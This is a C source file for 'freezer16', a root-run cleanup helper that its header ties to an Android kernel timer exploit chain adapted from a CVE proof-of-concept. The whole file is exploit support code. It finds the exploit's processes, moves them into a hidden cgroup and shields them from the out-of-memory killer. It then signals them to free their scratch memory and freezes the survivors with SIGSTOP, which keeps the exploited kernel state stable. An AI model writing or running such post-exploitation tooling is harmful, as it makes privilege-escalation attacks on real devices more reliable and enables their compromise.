/*
 * freezer16 - post-exploit cleanup helper for the iPA2453 timer chain.
 *
 * Adapted from misaka-20002/CVE-2026-98260 (MIT), src/freezer.c.
 *
 * It runs from a fresh exec so the cleanup does not depend on the exploit's
 * own state: it migrates the timer tree into a private cgroup, makes every
 * member drop its fragmented VMA range and its 48 MB scratch buffer, then
 * stops the survivors.
 *
 * usage: freezer16 [exploit_path] [delay_ms]
 *   exploit_path defaults to /data/local/tmp/timer_vivo16
 *   a bare first argument (no '/') is taken as the process name
 *   a numeric first argument is taken as the delay
 *
 * Must run as root: the parked processes need signals that uid 2000 cannot
 * deliver.
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>

static int logfd = -1;
static const char *g_path = "/data/local/tmp/timer_vivo16";
static char g_comm[16];      /* basename, truncated exactly like comm */

static void logmsg(const char *s)
{
    if (logfd >= 0)
        (void)!write(logfd, s, strlen(s));
}

/* Print the slab and memory numbers that matter for the cleanup. */
static void dump_stats(const char *tag)
{
    char buf[384], line[256];
    FILE *f;
    int n;

    f = fopen("/proc/slabinfo", "r");
    if (f)
    {
        while (fgets(line, sizeof(line), f))
        {
            if (strncmp(line, "vm_area_struct", 14) &&
                strncmp(line, "vma_lock", 8) &&
                strncmp(line, "skbuff_head_cache", 17) &&
                strncmp(line, "posix_timers_cache", 18))
                continue;
            n = snprintf(buf, sizeof(buf), "[freezer] %s %s", tag, line);
            if (n > 0 && n < (int)sizeof(buf))
                logmsg(buf);
        }
        fclose(f);
    }
    f = fopen("/proc/meminfo", "r");
    if (f)
    {
        while (fgets(line, sizeof(line), f))
        {
            if (strncmp(line, "MemFree:", 8) &&
                strncmp(line, "SUnreclaim:", 11) &&
                strncmp(line, "Slab:", 5))
                continue;
            n = snprintf(buf, sizeof(buf), "[freezer] %s %s", tag, line);
            if (n > 0 && n < (int)sizeof(buf))
                logmsg(buf);
        }
        fclose(f);
    }
}

static void set_name(const char *name)
{
    size_t i;

    for (i = 0; i < sizeof(g_comm) - 1 && name[i]; i++)
        g_comm[i] = name[i];
    g_comm[i] = 0;
}

static void set_target(const char *path)
{
    const char *slash = strrchr(path, '/');

    g_path = path;
    set_name(slash ? slash + 1 : path);
}

static int is_ours(const char *pid, const char *comm)
{
    char path[64], buf[256];
    ssize_t n;

    /* A target caught mid-exec keeps the name the kernel set for the exec
     * thread; those are still ours. */
    if (!strcmp(comm, "exe") || !strcmp(comm, "yexec"))
        return 1;
    if (g_comm[0] && !strcmp(comm, g_comm))
        return 1;
    /* the generic name the app usually installs */
    if (!strcmp(comm, "timer"))
        return 1;
    snprintf(path, sizeof(path), "/proc/%s/exe", pid);
    n = readlink(path, buf, sizeof(buf) - 1);
    if (n > 0)
    {
        buf[n] = 0;
        if (!strcmp(buf, g_path))
            return 1;
    }
    return 0;
}

static int read_state(const char *pid)
{
    char path[64], buf[256];
    int fd, r;
    char *p;

    snprintf(path, sizeof(path), "/proc/%s/stat", pid);
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return 0;
    r = (int)read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (r <= 0)
        return 0;
    buf[r] = 0;
    p = strrchr(buf, ')');
    if (!p || p[1] != ' ' || !p[2])
        return 0;
    return p[2];
}

/*
 * Resume stopped members just long enough to run the SIGUSR1 handler: a
 * pending signal is not delivered while the task is stopped.  Only helpers
 * and the parked parent are stopped at this point - every plant's target was
 * SIGKILLed and is a zombie - so resuming cannot touch a stale timerqueue.
 * SIGCONT and SIGUSR1 go out in the same pass to keep the window small.
 */
static int release_sweep(void)
{
    DIR *pd = opendir("/proc");
    struct dirent *de;
    int me = (int)getpid();
    int n = 0;

    if (!pd)
        return 0;
    while ((de = readdir(pd)))
    {
        char path[64], comm[64];
        int fd, r, pid;

        if (de->d_name[0] < '0' || de->d_name[0] > '9')
            continue;
        pid = atoi(de->d_name);
        if (pid == me || pid <= 1)
            continue;
        snprintf(path, sizeof(path), "/proc/%s/comm", de->d_name);
        fd = open(path, O_RDONLY);
        if (fd < 0)
            continue;
        r = (int)read(fd, comm, sizeof(comm) - 1);
        close(fd);
        if (r <= 0)
            continue;
        comm[r] = 0;
        if (!is_ours(de->d_name, comm))
            continue;
        if (read_state(de->d_name) == 'T')
            (void)kill(pid, SIGCONT);
        if (kill(pid, SIGUSR1) == 0)
            n++;
    }
    closedir(pd);
    return n;
}

static int sweep(int sig)
{
    DIR *pd = opendir("/proc");
    struct dirent *de;
    int me = (int)getpid();
    int n = 0;

    if (!pd)
        return 0;
    while ((de = readdir(pd)))
    {
        char path[64], comm[64];
        int fd, r, pid;

        if (de->d_name[0] < '0' || de->d_name[0] > '9')
            continue;
        pid = atoi(de->d_name);
        if (pid == me || pid <= 1)
            continue;
        snprintf(path, sizeof(path), "/proc/%s/comm", de->d_name);
        fd = open(path, O_RDONLY);
        if (fd < 0)
            continue;
        r = (int)read(fd, comm, sizeof(comm) - 1);
        close(fd);
        if (r <= 0)
            continue;
        comm[r] = 0;
        if (!is_ours(de->d_name, comm))
            continue;
        if (kill(pid, sig) == 0)
            n++;
    }
    closedir(pd);
    return n;
}

static int migrate(void)
{
    const char *dir = "/sys/fs/cgroup/timer";
    char path[128], comm[64], adj[64];
    struct dirent *de;
    DIR *pd;
    int fd, cf, n, moved = 0;

    if (mkdir(dir, 0755) != 0 && errno != EEXIST)
        logmsg("[freezer] mkdir /sys/fs/cgroup/timer failed\n");
    /* cgroupfs creates the directory 0755 no matter what mkdir() asks for, so
     * drop the "other" bits: writes already need CAP_SYS_ADMIN, but 0755 lets
     * any uid enumerate our pids through cgroup.procs. */
    if (chmod(dir, 0700) != 0)
        logmsg("[freezer] chmod /sys/fs/cgroup/timer failed\n");
    snprintf(path, sizeof(path), "%s/cgroup.procs", dir);
    fd = open(path, O_WRONLY);
    if (fd < 0)
    {
        logmsg("[freezer] open cgroup.procs failed\n");
        return 0;
    }
    pd = opendir("/proc");
    if (pd)
    {
        while ((de = readdir(pd)))
        {
            int pid, r;

            if (de->d_name[0] < '0' || de->d_name[0] > '9')
                continue;
            pid = atoi(de->d_name);
            if (pid <= 1 || pid == (int)getpid())
                continue;
            snprintf(path, sizeof(path), "/proc/%s/comm", de->d_name);
            cf = open(path, O_RDONLY);
            if (cf < 0)
                continue;
            r = (int)read(cf, comm, sizeof(comm) - 1);
            close(cf);
            if (r <= 0)
                continue;
            comm[r] = 0;
            if (!is_ours(de->d_name, comm))
                continue;
            r = (int)strlen(de->d_name);
            if (write(fd, de->d_name, r) == r)
                moved++;
            snprintf(adj, sizeof(adj), "/proc/%s/oom_score_adj", de->d_name);
            cf = open(adj, O_WRONLY);
            if (cf >= 0)
            {
                (void)write(cf, "-1000", 5);
                close(cf);
            }
        }
        closedir(pd);
    }
    close(fd);
    return moved;
}

int main(int argc, char **argv)
{
    char buf[192];
    int delay = 0;
    int rel, frz;

    /* Seed name/path from the default target so a bare "freezer16 0" still
     * matches by comm. */
    set_target(g_path);

    if (argc > 1)
    {
        if (argv[1][0] == '/')
        {
            set_target(argv[1]);
            if (argc > 2)
                delay = atoi(argv[2]);
        }
        else if (argv[1][0] >= '0' && argv[1][0] <= '9')
        {
            delay = atoi(argv[1]);
        }
        else
        {
            set_name(argv[1]);
            if (argc > 2)
                delay = atoi(argv[2]);
        }
    }

    logfd = open("/data/local/tmp/freezer.log",
                 O_WRONLY | O_CREAT | O_APPEND, 0644);
    snprintf(buf, sizeof(buf), "[freezer] start pid=%d target=%s comm=%s delay=%d\n",
             (int)getpid(), g_path, g_comm, delay);
    logmsg(buf);

    if (delay > 0)
        usleep((useconds_t)delay * 1000);

    dump_stats("before");
    snprintf(buf, sizeof(buf), "[freezer] migrated %d procs\n", migrate());
    logmsg(buf);
    dump_stats("migrated");

    rel = release_sweep();
    snprintf(buf, sizeof(buf), "[freezer] release signalled to %d\n", rel);
    logmsg(buf);

    /* Give the handlers time to finish: SIGSTOP is taken on the next syscall
     * return, so stopping too early freezes a member mid-handler. */
    usleep(1000000);
    dump_stats("released");

    frz = sweep(SIGSTOP);
    snprintf(buf, sizeof(buf), "[freezer] stop sent to %d\n", frz);
    logmsg(buf);

    dump_stats("frozen");
    logmsg("[freezer] done\n");
    close(logfd);
    return 0;
}
